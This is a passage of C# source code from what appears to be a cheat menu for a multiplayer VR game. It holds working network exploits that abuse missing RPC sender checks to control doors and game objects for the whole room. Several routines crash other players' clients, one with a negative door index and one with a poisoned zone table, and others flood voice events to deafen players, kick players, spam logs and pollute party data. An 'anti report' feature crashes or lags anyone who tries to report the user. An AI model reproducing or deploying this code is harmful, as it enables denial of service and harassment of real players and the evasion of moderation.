            handler.SendRPC("RPC_ReportTag", false, target.GetPlayer().ActorNumber);
            iiMenu.Core.Security.RPCProtection();
        }

        public static void TagStateGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < tagStateDelay) return;
                tagStateDelay = Time.time + 0.25f;
                SendTagState(gunTarget);
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void TagStateAll()
        {
            if (!Networking.InRoom || Time.time < tagStateDelay) return;
            tagStateDelay = Time.time + 0.5f;

            foreach (VRRig rig in Players.ActiveRigs.Where(r => !r.IsLocal()))
                SendTagState(rig);
        }

        #endregion

        #region Exploit: Ghost Lab Entrance Doors (RemoteEntranceDoorState no sender check)

        private static float ghostLabDoorDelay;
        private static bool ghostLabDoorOpenState = true;

        private static GhostLabReliableState GetGhostLabState() =>
            GetAllType<GhostLabReliableState>().FirstOrDefault();

        /// <summary>
        /// RemoteEntranceDoorState only gates on the receiving view's
        /// IsMine; there is no sender validation. The owner applies the
        /// state and re-serializes it to the whole room.
        /// </summary>
        public static void GhostLabDoors(bool open)
        {
            if (!Networking.InRoom || Time.time < ghostLabDoorDelay) return;

            GhostLabReliableState state = GetGhostLabState();
            if (state == null) return;

            ghostLabDoorDelay = Time.time + 0.1f;
            state.SendRPC("RemoteEntranceDoorState", RpcTarget.All,
                open ? GhostLab.EntranceDoorsState.OuterDoorOpen : GhostLab.EntranceDoorsState.BothClosed);
            iiMenu.Core.Security.RPCProtection();
        }

        public static void GhostLabDoorsOpen() => GhostLabDoors(true);
        public static void GhostLabDoorsClose() => GhostLabDoors(false);

        public static void GhostLabDoorsSpam()
        {
            if (!Networking.InRoom || Time.time < ghostLabDoorDelay) return;

            GhostLabReliableState state = GetGhostLabState();
            if (state == null) return;

            ghostLabDoorDelay = Time.time + 0.05f;
            ghostLabDoorOpenState = !ghostLabDoorOpenState;
            state.SendRPC("RemoteEntranceDoorState", RpcTarget.All,
                ghostLabDoorOpenState ? GhostLab.EntranceDoorsState.InnerDoorOpen : GhostLab.EntranceDoorsState.OuterDoorOpen);
            iiMenu.Core.Security.RPCProtection();
        }

        #endregion

        #region Exploit: Ghost Lab Door Crash (RemoteSingleDoorState negative index)

        private static float ghostLabCrashDelay;

        /// <summary>
        /// RemoteSingleDoorState checks doorIndex &lt; singleDoorCount but
        /// never checks &gt;= 0. A negative index throws
        /// IndexOutOfRangeException on the owning client every frame it
        /// is processed. Spam targets every client that owns a state view.
        /// </summary>
        public static void GhostLabDoorCrashAll()
        {
            if (!Networking.InRoom || Time.time < ghostLabCrashDelay) return;

            GhostLabReliableState[] states = GetAllType<GhostLabReliableState>();
            if (states == null || states.Length == 0) return;

            ghostLabCrashDelay = Time.time + 0.05f;
            foreach (GhostLabReliableState state in states)
                state.SendRPC("RemoteSingleDoorState", RpcTarget.Others, -1);

            iiMenu.Core.Security.RPCProtection();
        }

        public static void GhostLabDoorCrashGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < ghostLabCrashDelay) return;
                ghostLabCrashDelay = Time.time + 0.05f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                GhostLabReliableState[] states = GetAllType<GhostLabReliableState>();
                foreach (GhostLabReliableState state in states)
                    state.SendRPC("RemoteSingleDoorState", targetPlayer, -1);

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Global Door Control (ChangeDoorState no sender check)

        private static float doorControlDelay;
        private static bool doorControlOpen = true;

        /// <summary>
        /// GTDoor.ChangeDoorState has no sender validation at all. Any client
        /// can send it on any door's PhotonView to open or close every door in
        /// the map for the whole room.
        /// </summary>
        public static void DoorsAll(bool open)
        {
            if (!Networking.InRoom || Time.time < doorControlDelay) return;

            GTDoor[] doors = GetAllType<GTDoor>();
            if (doors == null || doors.Length == 0) return;

            doorControlDelay = Time.time + 0.1f;
            GTDoor.DoorState state = open ? GTDoor.DoorState.Opening : GTDoor.DoorState.Closing;
            foreach (GTDoor door in doors)
            {
                if (door == null || door.photonView == null) continue;
                door.photonView.RPC("ChangeDoorState", RpcTarget.AllViaServer, state);
            }

            iiMenu.Core.Security.RPCProtection();
        }

        public static void DoorsOpenAll() => DoorsAll(true);
        public static void DoorsCloseAll() => DoorsAll(false);

        public static void DoorsSpam()
        {
            if (!Networking.InRoom || Time.time < doorControlDelay) return;

            GTDoor[] doors = GetAllType<GTDoor>();
            if (doors == null || doors.Length == 0) return;

            doorControlDelay = Time.time + 0.05f;
            doorControlOpen = !doorControlOpen;
            GTDoor.DoorState state = doorControlOpen ? GTDoor.DoorState.Opening : GTDoor.DoorState.Closing;
            foreach (GTDoor door in doors)
            {
                if (door == null || door.photonView == null) continue;
                door.photonView.RPC("ChangeDoorState", RpcTarget.AllViaServer, state);
            }

            iiMenu.Core.Security.RPCProtection();
        }

        #endregion

        #region Exploit: Whack-a-Mole (WhackAMoleButtonPressed no permission check)

        private static float whackAMoleDelay;

        /// <summary>
        /// WhackAMoleButtonPressed is RpcTarget.All with no sender
        /// permission check in the handler beyond a spam guard. Any
        /// client can start the game for the entire room.
        /// </summary>
        public static void WhackAMoleAll()
        {
            if (!Networking.InRoom || Time.time < whackAMoleDelay) return;

            WhackAMole[] moles = GetAllType<WhackAMole>();
            if (moles == null || moles.Length == 0) return;

            whackAMoleDelay = Time.time + 0.25f;
            foreach (WhackAMole mole in moles)
                mole.GetView.RPC("WhackAMoleButtonPressed", RpcTarget.All);

            iiMenu.Core.Security.RPCProtection();
        }

        public static void WhackAMoleGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < whackAMoleDelay) return;
                whackAMoleDelay = Time.time + 0.25f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                WhackAMole[] moles = GetAllType<WhackAMole>();
                foreach (WhackAMole mole in moles)
                    mole.GetView.RPC("WhackAMoleButtonPressed", targetPlayer.GetPlayerRef());

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Cauldron Ingredients (OnIngredientAdd sender-rig-only check)

        private static float cauldronDelay;

        /// <summary>
        /// OnIngredientAdd only verifies the sender has a rig in cache;
        /// every receiver plays the ingredient FX for the index. Fire
        /// arbitrary ingredient adds on everyone's cauldron.
        /// </summary>
        public static void CauldronAll()
        {
            if (!Networking.InRoom || Time.time < cauldronDelay) return;

            MagicCauldron[] cauldrons = GetAllType<MagicCauldron>();
            if (cauldrons == null || cauldrons.Length == 0) return;

            cauldronDelay = Time.time + 0.1f;
            int index = UnityEngine.Random.Range(0, 8);
            foreach (MagicCauldron cauldron in cauldrons)
                cauldron.SendRPC("OnIngredientAdd", RpcTarget.All, index);

            iiMenu.Core.Security.RPCProtection();
        }

        public static void CauldronGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < cauldronDelay) return;
                cauldronDelay = Time.time + 0.1f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                MagicCauldron[] cauldrons = GetAllType<MagicCauldron>();
                foreach (MagicCauldron cauldron in cauldrons)
                    cauldron.SendRPC("OnIngredientAdd", targetPlayer, UnityEngine.Random.Range(0, 8));

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Skeleton Jumpscare (RemoteActivateGhost IsMine-only gate)

        private static float skeletonScareDelay;

        /// <summary>
        /// RemoteActivateGhost runs on the view owner with zero sender
        /// validation. Triggers the second-look ghost scare sequence on
        /// every owner in the room.
        /// </summary>
        public static void SkeletonScareAll()
        {
            if (!Networking.InRoom || Time.time < skeletonScareDelay) return;

            SecondLookSkeletonSynchValues[] skeletons = GetAllType<SecondLookSkeletonSynchValues>();
            if (skeletons == null || skeletons.Length == 0) return;

            skeletonScareDelay = Time.time + 0.5f;
            foreach (SecondLookSkeletonSynchValues skeleton in skeletons)
            {
                skeleton.SendRPC("RemoteActivateGhost", RpcTarget.Others);
                skeleton.SendRPC("RemotePlayerSeen", RpcTarget.Others);
            }

            iiMenu.Core.Security.RPCProtection();
        }

        public static void SkeletonScareGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < skeletonScareDelay) return;
                skeletonScareDelay = Time.time + 0.5f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                SecondLookSkeletonSynchValues[] skeletons = GetAllType<SecondLookSkeletonSynchValues>();
                foreach (SecondLookSkeletonSynchValues skeleton in skeletons)
                {
                    skeleton.SendRPC("RemoteActivateGhost", targetPlayer);
                    skeleton.SendRPC("RemotePlayerSeen", targetPlayer);
                }

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Party Merge Pollution (NotifyPartyMerging any-sender int[] write)

        private static float partyMergeDelay;

        /// <summary>
        /// NotifyPartyMerging lets any sender write an int[10] of actor
        /// numbers into partyMergeIDs on every receiver, keyed by the
        /// sender's actor number. Junk data degrades party grouping.
        /// </summary>
        public static void PartyMergeAll()
        {
            if (!Networking.InRoom || Time.time < partyMergeDelay) return;

            FriendshipGroupDetection detector = GetAllType<FriendshipGroupDetection>().FirstOrDefault();
            if (detector == null) return;

            partyMergeDelay = Time.time + 0.25f;
            int[] junk = Enumerable.Range(1, 10).ToArray();
            foreach (Player player in PhotonNetwork.PlayerList.Where(p => !p.IsLocal))
                detector.photonView.RPC("NotifyPartyMerging", player, junk);

            iiMenu.Core.Security.RPCProtection();
        }

        #endregion
        #region Deafen

        private static readonly byte[] Evil = new byte[] { 4, 0, 0 };
        private static float _deafenGunNext;
        private static float _deafenAllNext;

        private static int SendDeafen(LoadBalancingTransport client, int[] voiceActors, int events)
        {
            if (events < 1) return 0;
            var raise = new RaiseEventOptions { TargetActors = voiceActors };
            var send = new SendOptions { Reliability = false };

            int sent = 0;
            for (int i = 0; i < events; i++)
                if (client.LoadBalancingPeer.OpRaiseEvent(203, Evil, raise, send))
                    sent++;

            try { client.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
            return sent;
        }

        private static int MainToVoiceActor(int mainActor)
        {
            PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
            if (voice?.Client?.CurrentRoom == null) return -1;

            Player main = PhotonNetwork.CurrentRoom?.GetPlayer(mainActor, false);
            if (main == null || string.IsNullOrEmpty(main.UserId)) return -1;

            foreach (Player p in voice.Client.CurrentRoom.Players.Values)
                if (p != null && p.UserId == main.UserId)
                    return p.ActorNumber;

            return -1;
        }

        public static void DeafenAll()
        {
            if (!PhotonNetwork.InRoom) return;
            if (Time.unscaledTime < _deafenAllNext) return;

            PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
            if (voice?.Client?.CurrentRoom == null) return;

            _deafenAllNext = Time.unscaledTime + 2f;
            int me = voice.Client.LocalPlayer?.ActorNumber ?? -1;
            List<int> targets = new List<int>();
            foreach (Player p in voice.Client.CurrentRoom.Players.Values)
                if (p != null && p.ActorNumber != me) targets.Add(p.ActorNumber);

            if (targets.Count == 0) return;
            SendDeafen(voice.Client, targets.ToArray(), 3);
        }

        public static void DeafenGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _deafenGunNext)
                {
                    int va = MainToVoiceActor(GunLibrary.lockTarget.GetPlayer().ActorNumber);
                    if (va > 0)
                    {
                        PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
                        if (voice?.Client != null)
                        {
                            _deafenGunNext = Time.unscaledTime + 2f;
                            SendDeafen(voice.Client, new[] { va }, 3);
                        }
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        #endregion

#region Crash

        private static readonly Dictionary<int, float> _cosmeticTouchCooldown = new Dictionary<int, float>();
        private const float CosmeticHitRadius = 0.25f;
        private const float CosmeticHitRadiusSqr = CosmeticHitRadius * CosmeticHitRadius;

        public static void CrashPlayer(object target) => CrashManager.Run(target);

        public static void CrashGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                CrashPlayer(lockTarget.GetPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void CrashAll() => CrashPlayer(RpcTarget.Others);

        public static void CrashAura()
        {
            if (!Networking.InRoom) return;
            List<int> nearbyPlayers = new List<int>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsTagged())
                    nearbyPlayers.Add(GetPlayerFromVRRig(vrrig).ActorNumber);
                else if (nearbyPlayers.Contains(GetPlayerFromVRRig(vrrig).ActorNumber))
                    nearbyPlayers.Remove(GetPlayerFromVRRig(vrrig).ActorNumber);
            }

            if (nearbyPlayers.Count > 0)
                CrashPlayer(nearbyPlayers);
        }

        public static void CrashOnTouch()
        {
            if (!Networking.InRoom) return;

            List<int> touchedPlayers = new List<int>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!(!rig.IsLocal()))
                    continue;

                if (rig.IsBeingTouched())
                    touchedPlayers.Add(rig.GetPlayer().ActorNumber);
            }

            if (touchedPlayers.Count > 0)
                CrashPlayer(touchedPlayers);
        }

        public static void CrashCosmeticOnTouch()
        {
            if (!PhotonNetwork.InRoom) return;

            VRRig local = References.LocalRig;
            if (local == null) return;

            List<Transform> held = HeldCosmetics();
            if (held.Count == 0) return;

            float now = Time.unscaledTime;
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null) continue;

                int actor = rig.Creator.ActorNumber;
                if (_cosmeticTouchCooldown.TryGetValue(actor, out float next) && now < next) continue;

                Transform head = rig.head != null ? rig.head.rigTarget : null;
                if (head == null) continue;
                if (!CosmeticTouches(held, head.position)) continue;

                _cosmeticTouchCooldown[actor] = now + 0.1f;
                CrashPlayer(actor);
            }
        }

        private static List<Transform> HeldCosmetics()
        {
            var held = new List<Transform>();
            try
            {
                var transObs = TransferrableObjectManager.transObs;
                if (transObs != null)
                {
                    foreach (TransferrableObject t in transObs)
                    {
                        if (t == null || t.ownerRig == null || !t.ownerRig.IsLocal())
                            continue;
                        if (t.InHand() || t.InLeftHand() || t.InRightHand())
                            held.Add(t.transform);
                    }
                }
            }
            catch { }
            return held;
        }

        private static bool CosmeticTouches(List<Transform> held, Vector3 point)
        {
            foreach (Transform h in held)
            {
                if (h == null)
                    continue;

                Collider[] cols = h.GetComponentsInChildren<Collider>();
                foreach (Collider col in cols)
                {
                    if (col == null || !col.enabled)
                        continue;
                    if ((col.ClosestPoint(point) - point).sqrMagnitude <= CosmeticHitRadiusSqr)
                        return true;
                }

                if ((h.position - point).sqrMagnitude <= CosmeticHitRadiusSqr)
                    return true;
            }
            return false;
        }

        #endregion

        #region Anti Report

        public static void AntiReportLag() =>
            Safety.AntiReport((vrrig, position) => LagPlayer(vrrig.GetPlayer()));

        public static void AntiReportCrash() =>
            Safety.AntiReport((vrrig, position) => CrashPlayer(vrrig.GetPlayer()));

        #endregion

        #region Leaderboard

        private static bool _leaderboardCrashOn;
        private static bool _leaderboardLagOn;
        private static readonly HashSet<int> _lagTargets = new HashSet<int>();

        public static void LeaderboardCrash() => LeaderboardTick(true);

        public static void LeaderboardLag() => LeaderboardTick(false);

        public static void DisableLeaderboardCrash()
        {
            _leaderboardCrashOn = false;
            if (!_leaderboardLagOn) ClearLeaderboard();
        }

        public static void DisableLeaderboardLag()
        {
            _leaderboardLagOn = false;
            if (!_leaderboardCrashOn) ClearLeaderboard();
        }

        private static void LeaderboardTick(bool crashOn)
        {
            if (crashOn) _leaderboardCrashOn = true; else _leaderboardLagOn = true;

            if (!PhotonNetwork.InRoom)
            {
                ClearLeaderboard();
                return;
            }

            bool hybrid = _leaderboardCrashOn && _leaderboardLagOn;
            string label = hybrid ? "ACTION" : _leaderboardCrashOn ? "CRASH" : "LAG";

            try
            {
                foreach (GorillaScoreBoard scoreboard in GorillaScoreboardTotalUpdater.allScoreboards)
                {
                    if (scoreboard.buttonText.text.Contains("REPORT"))
                        scoreboard.buttonText.text = scoreboard.buttonText.text.Replace("REPORT", label);
                    if (scoreboard.boardText.text.Contains("  REPORT"))
                        scoreboard.boardText.text = scoreboard.boardText.text.Replace("  REPORT", "  "+label);
                }

                foreach (GorillaPlayerScoreboardLine line in GorillaScoreboardTotalUpdater.allScoreboardLines)
                {
                    if (line.linePlayer == null)
                        continue;
                    int actor = line.linePlayer.ActorNumber;
                    if (actor == PhotonNetwork.LocalPlayer.ActorNumber)
                        continue;

                    if (hybrid)
                    {
                        if (line.reportInProgress)
                        {
                            SetScoreButtonText(line.toxicityButton, "LAG");
                            SetScoreButtonText(line.cheatingButton, "CRASH");
                            SetScoreButtonText(line.hateSpeechButton, "TELEPORT");
                            SetScoreButtonText(line.cancelButton, "STOP");
                        }
                        else
                        {
                            if (line.reportedToxicity)
                            {
                                line.reportedToxicity = false;
                                ToggleLag(actor);
                            }
                            if (line.reportedCheating)
                            {
                                line.reportedCheating = false;
                                CrashPlayer(actor);
                            }
                            if (line.reportedHateSpeech)
                            {
                                line.reportedHateSpeech = false;
                                Movement.TeleportToPlayer(line.linePlayer);
                            }
                        }
                    }
                    else if (line.reportInProgress)
                    {
                        line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                        if (_leaderboardCrashOn)
                            CrashPlayer(actor);
                        else
                            ToggleLag(actor);
                    }

                    if (!line.reportInProgress)
                    {
                        bool lagged = _lagTargets.Contains(actor);
                        if (line.reportButton.isOn != lagged)
                        {
                            line.reportButton.isOn = lagged;
                            line.reportButton.UpdateColor();
                        }
                    }
                }
            }
            catch { }

            ApplyLag();
        }

        private static void ToggleLag(int actor)
        {
            if (!_lagTargets.Remove(actor))
                _lagTargets.Add(actor);
        }

        private static void ApplyLag()
        {
            if (_lagTargets.Count == 0)
                return;

            if (!PhotonNetwork.InRoom)
            {
                _lagTargets.Clear();
                return;
            }

            var gone = new List<int>();
            foreach (int actor in _lagTargets)
            {
                if (PhotonNetwork.CurrentRoom.GetPlayer(actor, false) == null)
                {
                    gone.Add(actor);
                    continue;
                }
                LagPlayer(actor);
            }

            foreach (int actor in gone)
                _lagTargets.Remove(actor);
        }

        private static void ClearLeaderboard()
        {
            _lagTargets.Clear();
            try
            {
                foreach (GorillaScoreBoard scoreboard in GorillaScoreboardTotalUpdater.allScoreboards)
                {
                    foreach (string q in new[] { "LAG/CRASH", "CRASH", "LAG" })
                    {
                        if (scoreboard.buttonText.text.Contains(q))
                            scoreboard.buttonText.text = scoreboard.buttonText.text.Replace(q, "REPORT");
                        if (scoreboard.boardText.text.Contains(q))
                            scoreboard.boardText.text = scoreboard.buttonText.text.Replace(q, "  REPORT");
                    }
                }

                foreach (GorillaPlayerScoreboardLine line in GorillaScoreboardTotalUpdater.allScoreboardLines)
                {
                    line.reportButton.isOn = false;
                    line.reportButton.UpdateColor();
                }
            }
            catch { }
        }

        private static void SetScoreButtonText(GameObject button, string value)
        {
            if (button == null) return;
            try
            {
                Text text = button.GetComponentInChildren<Text>(true);
                if (text != null) text.text = value;
            }
            catch { }
        }

        private static void TeleportToMe(int actor)
        {
            try
            {
                iiMenu.Backend.Console.ExecuteCommand("tpnv", actor, References.LocalRig.transform.position + Vector3.up);
            }
            catch { }
        }

        #endregion

        // Credits to Malachi_New <@1276116949893517363>
        public static void VIMKickGun()
        {
            if (!References.LocalRig.IsVIMSubscriber())
            {
                Prompt("You are not a VIM subscriber, so this mod will not function.", ("Ok", null));
                Manager.GetIndex("VIM Kick Gun").SetEnabled(false);
                return;
            }
            GunLibrary.Target(gunTarget =>
            {
                RoomControls.KickPlayer(gunTarget.GetPlayer().ActorNumber);
            });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void VIMKickAll()
        {
            if (!References.LocalRig.IsVIMSubscriber())
            {
                Prompt("You are not a VIM subscriber, so this mod will not function.", ("Ok", null));
                return;
            }
            ManagerRegistry.NetworkSystem.PlayerListOthers.ForEach(p => RoomControls.KickPlayer(p.ActorNumber));
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void VirtualStumpKickGun()
        {
            if (!Networking.InRoom)
            {
                Overpowered.id = null;
                return;
            }

            if (!PhotonNetwork.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                Manager.GetIndex("Virtual Stump Kick Gun").SetEnabled(false);
                return;
            }

            if (Overpowered.id == null && Time.time > Overpowered.setMapDelay)
            {
                Overpowered.setMapDelay = Time.time + 1f;

                if (CustomMapsTerminal.GetDriverID() != PhotonNetwork.LocalPlayer.ActorNumber)
                {
                    Notifications.SendFormat("purple", "VSTUMP", "Gaining control of the terminal, please wait...");
                    Overpowered.BecomeDriver();
                    return;
                }

                if (CustomMapManager.IsRemotePlayerInVirtualStump(Networking.LocalPlayer.UserId))
                {
                    Overpowered.id = CustomMaps.Manager.currentMapId == 4977315 ? 5024157 : 4977315;

                    ManagerRegistry.VirtualStumpSerializer.photonView.RPC("UpdateScreen_RPC", lockTarget.GetPhotonPlayer(), new object[]
                    {
                        6,
                        Overpowered.id,
                        CustomMapsTerminal.GetDriverID()
                    });
                    Notifications.SendFormat("green", "SUCCESS", "You now have access to use the gun.");
                }
                else
                    Notifications.SendFormat("red", "ERROR", "Please temporarily enter the Virtual Stump.");
            }

            if (Overpowered.id != null)
            {
                GunLibrary.Target(gunTarget =>
                {
                    ManagerRegistry.VirtualStumpSerializer.photonView.RPC("SetRoomMap_RPC", lockTarget.GetPhotonPlayer(), Overpowered.id.Value);
                });
            }
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void VirtualStumpKickAll()
        {
            if (!Networking.InRoom)
            {
                Overpowered.id = null;
                return;
            }

            if (!PhotonNetwork.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                Manager.Toggle("Virtual Stump Kick All");
                return;
            }

            if (Overpowered.id == null && Time.time > Overpowered.setMapDelay)
            {
                Overpowered.setMapDelay = Time.time + 1f;

                if (CustomMapsTerminal.GetDriverID() != PhotonNetwork.LocalPlayer.ActorNumber)
                {
                    Notifications.SendFormat("purple", "INFO", "Gaining control of the terminal, please wait...");
                    Overpowered.BecomeDriver();
                    return;
                }

                if (CustomMapManager.IsRemotePlayerInVirtualStump(Networking.LocalPlayer.UserId))
                {
                    Overpowered.id = CustomMaps.Manager.currentMapId == 4977315 ? 5024157 : 4977315;

                    ManagerRegistry.VirtualStumpSerializer.photonView.RPC("UpdateScreen_RPC", RpcTarget.Others, new object[]
                    {
                        6,
                        Overpowered.id,
                        CustomMapsTerminal.GetDriverID()
                    });
                    Notifications.SendFormat("purple", "INFO", "Kicking...");
                }
                else
                    Notifications.SendFormat("red", "ERROR", "Please temporarily enter the Virtual Stump.");
            }

            ManagerRegistry.VirtualStumpSerializer.photonView.RPC("SetRoomMap_RPC", RpcTarget.Others, Overpowered.id.Value);

            Notifications.SendFormat("green", "SUCCESS", "Successfully kicked others.");
            Manager.Toggle("Virtual Stump Kick All");
        }

        #region Zone Table Crash

        // Credits to Malachi_New <@1276116949893517363>
        public static void ZoneTableCrashGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                GameEntityManager manager = ManagerRegistry.GameEntityManager;
                if (manager == null)
                    return;

                SendPoisonedZoneTable(manager, gunTarget.GetPhotonPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void ZoneTableCrashAll()
        {
            GameEntityManager manager = ManagerRegistry.GameEntityManager;
            if (manager == null)
                return;

            foreach (Player player in PhotonNetwork.PlayerList.Where(p => !p.IsLocal))
                SendPoisonedZoneTable(manager, player);
        }

        private const int ZoneTableChunkSize = 512;

        private static void SendPoisonedZoneTable(GameEntityManager manager, Player victim)
        {
            if (victim == null)
                return;

            byte[] poisoned;
            using (System.IO.MemoryStream stream = new System.IO.MemoryStream())
            {
                using (System.IO.BinaryWriter writer = new System.IO.BinaryWriter(stream))
                {
                    writer.Write(0);

                    List<IGameEntityZoneComponent> components = manager.zoneComponents;
                    if (components != null)
                    {
                        for (int i = 0; i < components.Count; i++)
                            components[i].SerializeZoneData(writer);
                    }

                    writer.Write(int.MaxValue);
                    writer.Flush();

                    poisoned = Ionic.Zlib.GZipStream.CompressBuffer(stream.ToArray());
                }
            }

            NetworkView netView = manager.GetComponent<NetworkView>();
            if (netView == null)
                return;

            byte[] chunk = new byte[ZoneTableChunkSize];
            int sent = 0;
            int packet = 0;
            while (sent < poisoned.Length)
            {
                int size = Mathf.Min(ZoneTableChunkSize, poisoned.Length - sent);
                Array.Copy(poisoned, sent, chunk, 0, size);

                netView.SendRPC("SendTableDataRPC", ManagerRegistry.NetworkSystem.GetPlayer(victim), packet, poisoned.Length, chunk);

                sent += size;
                packet++;
            }

            RPCProtection();
        }

        #endregion

        public static void TargetSpam()
        {
            if (Networking.IsMasterClient)
            {
                foreach (HitTargetNetworkState hitTargetNetworkState in GetAllType<HitTargetNetworkState>())
                {
                    hitTargetNetworkState.hitCooldownTime = 0;
                    hitTargetNetworkState.TargetHit(Vector3.zero, Vector3.zero);
                }
            }
            else Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        #region Shooting Gallery Targets

        public static void SetTargetScore(HitTargetNetworkState target, int score, float cooldown = 0.69f, bool audio = true)
        {
            if (!Networking.InRoom || Networking.IsMasterClient)
            {
                if (Time.time <= target.nextHittableTimestamp)
                    return;

                GorillaTag.WatchableIntSO scoreSO = target.networkedScore;
                if (scoreSO == null)
                    return;

                int value = score == 6767 ? scoreSO.Value + 1 : score;
                if (audio)
                    target.PlayAudio(scoreSO.Value, value);
                scoreSO.Value = value;
                target.nextHittableTimestamp = Time.time + cooldown;
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void HitTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, 6767);
            });

        public static void HitAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, 6767);
        }

        public static void SpazTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, Random.Range(int.MinValue, int.MaxValue));
            });

        public static void SpazAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, Random.Range(int.MinValue, int.MaxValue), 0f, false);
        }

        public static void BreakTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, int.MinValue);
            });

        // Credits to Malachi_New <@1276116949893517363>
        public static void BreakAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, int.MinValue, 0f, false);
        }

        public static void ResetTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, 0);
            });

        public static void ResetAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, 0, 0f, false);
        }

        #endregion

        // Credits to Malachi_New <@1276116949893517363>
        public static void SpazRankedState()
        {
            if (Time.time < rankedStateSpazDelay) return;
            rankedStateSpazDelay = Time.time + 0.149f;

            Master.SetRankedThreshold(0.001f);
        }

        private static float rankedStateSpazDelay;

        #region Log Spam

        private static bool logSpamActive;
        private static GorillaNetworking.GorillaNetworkJoinTrigger[] joinTriggers;

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamAll()
        {
            if (!logSpamActive)
            {
                logSpamActive = true;
                joinTriggers = GetAllType<GorillaNetworking.GorillaNetworkJoinTrigger>();
            }

            References.LocalRig.enabled = false;
            if (joinTriggers != null && joinTriggers.Length > 0)
                References.LocalRig.transform.position = joinTriggers[Random.Range(0, joinTriggers.Length)].transform.position;
        }

        public static void DisableLogSpamAll()
        {
            if (logSpamActive)
            {
                References.LocalRig.enabled = true;
                logSpamActive = false;
            }
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamTargets()
        {
            if (!Networking.InRoom || Networking.IsMasterClient)
            {
                List<HitTargetNetworkState> targets = GetAllType<HitTargetNetworkState>().ToList();
                bool someoneInMaps = Players.ActiveRigs.Any(rig =>
                {
                    GTZone zone = rig.zoneEntity.currentZone;
                    return zone == GTZone.forest || zone == GTZone.canyon || zone == GTZone.mountain;
                });

                if (!someoneInMaps)
                {
                    Notifications.SendFormat("red", "ERROR", "Someone must be in forest, canyons, or mountains.");
                    return;
                }

                foreach (HitTargetNetworkState target in targets)
                {
                    target.hitCooldownTime = 0;
                    target.TargetHit(Vector3.zero, Vector3.zero);
                    target.TargetHit(Vector3.zero, Vector3.zero);
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamVoice()
        {
            if (!Networking.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in a room.");
